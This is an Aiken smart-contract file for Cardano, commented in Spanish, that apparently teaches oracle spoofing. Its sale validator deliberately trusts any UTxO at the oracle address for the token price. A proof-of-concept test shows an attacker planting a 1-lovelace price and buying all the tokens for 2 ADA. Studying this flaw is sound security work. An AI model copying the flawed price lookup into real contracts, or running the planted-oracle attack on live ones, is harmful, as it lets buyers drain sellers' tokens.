// Para encontrar el precio, el validator acepta cualquier reference input que
// esté en la dirección del oráculo. Pero mandar un UTxO a una dirección de script no
// ejecuta ese script, así que cualquiera puede crear ahí un UTxO con el datum que quiera.
// Y quien elige los reference inputs es quien arma la tx:

// Asumimos que la tx gasta un solo UTxO de la venta (para evitar consideraciones por double satisfaction)

use aiken/collection/list
use cardano/address.{Script, VerificationKey}
use cardano/assets
use cardano/transaction.{
  InlineDatum, Input, Output, OutputReference, Transaction, find_input,
}
use tipos.{Precio, Venta}

// El token que se vende .
pub const token_policy: ByteArray = #"70c0"

pub const token_name: ByteArray = "TKN"

// Buscamos el primer utxo que apunte al adress del oráculo
// Acá está parte del problema, ya que vamos a tomar cualquiera que tenga la dirección como oráculo válido
pub fn precio_del_oraculo(oraculo: ByteArray, refs: List<Input>) -> Int {
  expect Some(ref) =
    list.find(
      refs,
      fn(i) { i.output.address.payment_credential == Script(oraculo) },
    )
  expect InlineDatum(data) = ref.output.datum
  expect precio: Precio = data
  precio.lovelace_por_token
}

/// Lovelace que la tx le paga al vendedor, sumando todos los outputs
pub fn pagado_a(vendedor: ByteArray, outputs: List<Output>) -> Int {
  list.foldl(
    outputs,
    0,
    fn(o, total) {
      if o.address.payment_credential == VerificationKey(vendedor) {
        total + assets.lovelace_of(o.value)
      } else {
        total
      }
    },
  )
}

pub fn puede_comprar(
  oraculo: ByteArray,
  venta: Venta,
  utxo: OutputReference,
  tx: Transaction,
) -> Bool {
  expect Some(input) = find_input(tx.inputs, utxo)
  let cantidad =
    assets.quantity_of(input.output.value, token_policy, token_name)
  let precio = precio_del_oraculo(oraculo, tx.reference_inputs)
  pagado_a(venta.vendedor, tx.outputs) >= cantidad * precio
}

/// `oraculo` es el hash del script donde vive el utxo del precio
validator venta_vulnerable(oraculo: ByteArray) {
  spend(
    datum: Option<Venta>,
    _redeemer: Data,
    utxo: OutputReference,
    self: Transaction,
  ) {
    expect Some(venta) = datum
    puede_comprar(oraculo, venta, utxo, self)
  }

  else(_) {
    fail
  }
}

// ---------------------------------------------------------------------------
// Helpers de test
// ---------------------------------------------------------------------------

const oraculo_hash: ByteArray = #"0a0a"

const venta_hash: ByteArray = #"5e11"

const vendedor: ByteArray = #"5e5e"

const comprador: ByteArray = #"c0c0"

// Cantidad de tokens q se vende
const cantidad: Int = 100

/// El precio "honesto" del oráculo por token. En lovelaces.
const precio_real: Int = 10_000_000

/// El precio que planta el atacante: 1 lovelace por token.
const precio_falso: Int = 1

const min_ada: Int = 2_000_000

//Todo esto arbitrario
const tx_id: ByteArray =
  #"0000000000000000000000000000000000000000000000000000000000000000"

/// Id de la tx que armó el operador al publicar el precio.
const tx_operador: ByteArray =
  #"0000000000000000000000000000000000000000000000000000000000000001"

/// Id de la tx que armó el atacante para plantar su UTxO.
const tx_atacante: ByteArray =
  #"0000000000000000000000000000000000000000000000000000000000000bad"

fn ref_venta() -> OutputReference {
  OutputReference { transaction_id: tx_id, output_index: 0 }
}

/// El UTxO de la venta: 100 TKN (más 2 ADA de min-ADA) en la dirección del script.
fn input_venta() -> Input {
  Input {
    output_reference: ref_venta(),
    output: Output {
      address: address.from_script(venta_hash),
      value: assets.from_lovelace(min_ada)
        //min_ada
        |> assets.add(token_policy, token_name, cantidad),
      datum: InlineDatum(Venta { vendedor }),
      reference_script: None,
    },
  }
}

/// Un UTxO en la dirección del oráculo con el precio dado, creado por la tx `creada_en`.
/// Lo único que distingue al del operador del plantado es esa referencia, y el
/// validator no la mira (tampoco podría: no sabe qué tx es "la del operador").
fn input_oraculo(creada_en: ByteArray, precio: Int) -> Input {
  Input {
    output_reference: OutputReference {
      transaction_id: creada_en,
      output_index: 0,
    },
    output: Output {
      address: address.from_script(oraculo_hash),
      value: assets.from_lovelace(min_ada),
      datum: InlineDatum(Precio { lovelace_por_token: precio }),
      reference_script: None,
    },
  }
}

fn pago(a: ByteArray, lovelace: Int) -> Output {
  Output {
    address: address.from_verification_key(a),
    value: assets.from_lovelace(lovelace),
    datum: transaction.NoDatum,
    reference_script: None,
  }
}

/// La tx de compra: gasta la venta, lee `oraculo` y le paga `monto` al vendedor.
fn tx_compra(oraculo: Input, monto: Int) -> Transaction {
  Transaction {
    ..transaction.placeholder,
    inputs: [input_venta()],
    reference_inputs: [oraculo],
    outputs: [pago(vendedor, monto), pago(comprador, min_ada)],
    extra_signatories: [comprador],
  }
}

// ---------------------------------------------------------------------------
// Tests: comportamiento legítimo
// ---------------------------------------------------------------------------

test compra_al_precio_real_se_aprueba() {
  let tx =
    tx_compra(input_oraculo(tx_operador, precio_real), cantidad * precio_real)
  puede_comprar(oraculo_hash, Venta { vendedor }, ref_venta(), tx)
}

test compra_pagando_de_menos_se_rechaza() {
  let tx =
    tx_compra(
      input_oraculo(tx_operador, precio_real),
      cantidad * precio_real - 1,
    )
  !puede_comprar(oraculo_hash, Venta { vendedor }, ref_venta(), tx)
}

// ---------------------------------------------------------------------------
// PoC: oráculo plantado
// ---------------------------------------------------------------------------
// Paso 1 (otra tx, antes): el atacante crea un output en la dirección del oráculo,
// con datum Precio { lovelace_por_token: 1 }. Crear un output no ejecuta el script
// del oráculo, así que el ledger no lo frena.
//
// Paso 2 (esta tx): gasta la venta y pone como reference input SOLO su UTxO, no el
// del operador. El validator lee precio 1 y exige 100 × 1 = 100 lovelace. El
// atacante paga lo mínimo que acepta el ledger (2 ADA) y se lleva todo a un valor menor de lo qu debería

test poc_oraculo_plantado_se_aprueba() {
  let plantado = input_oraculo(tx_atacante, precio_falso)
  let tx = tx_compra(plantado, min_ada)
  let aprueba = puede_comprar(oraculo_hash, Venta { vendedor }, ref_venta(), tx)
  // Con el oráculo real, ese mismo pago se rechaza: el bug es solo el precio leído.
  let con_el_real =
    puede_comprar(
      oraculo_hash,
      Venta { vendedor },
      ref_venta(),
      tx_compra(input_oraculo(tx_operador, precio_real), min_ada),
    )
  aprueba && !con_el_real
}
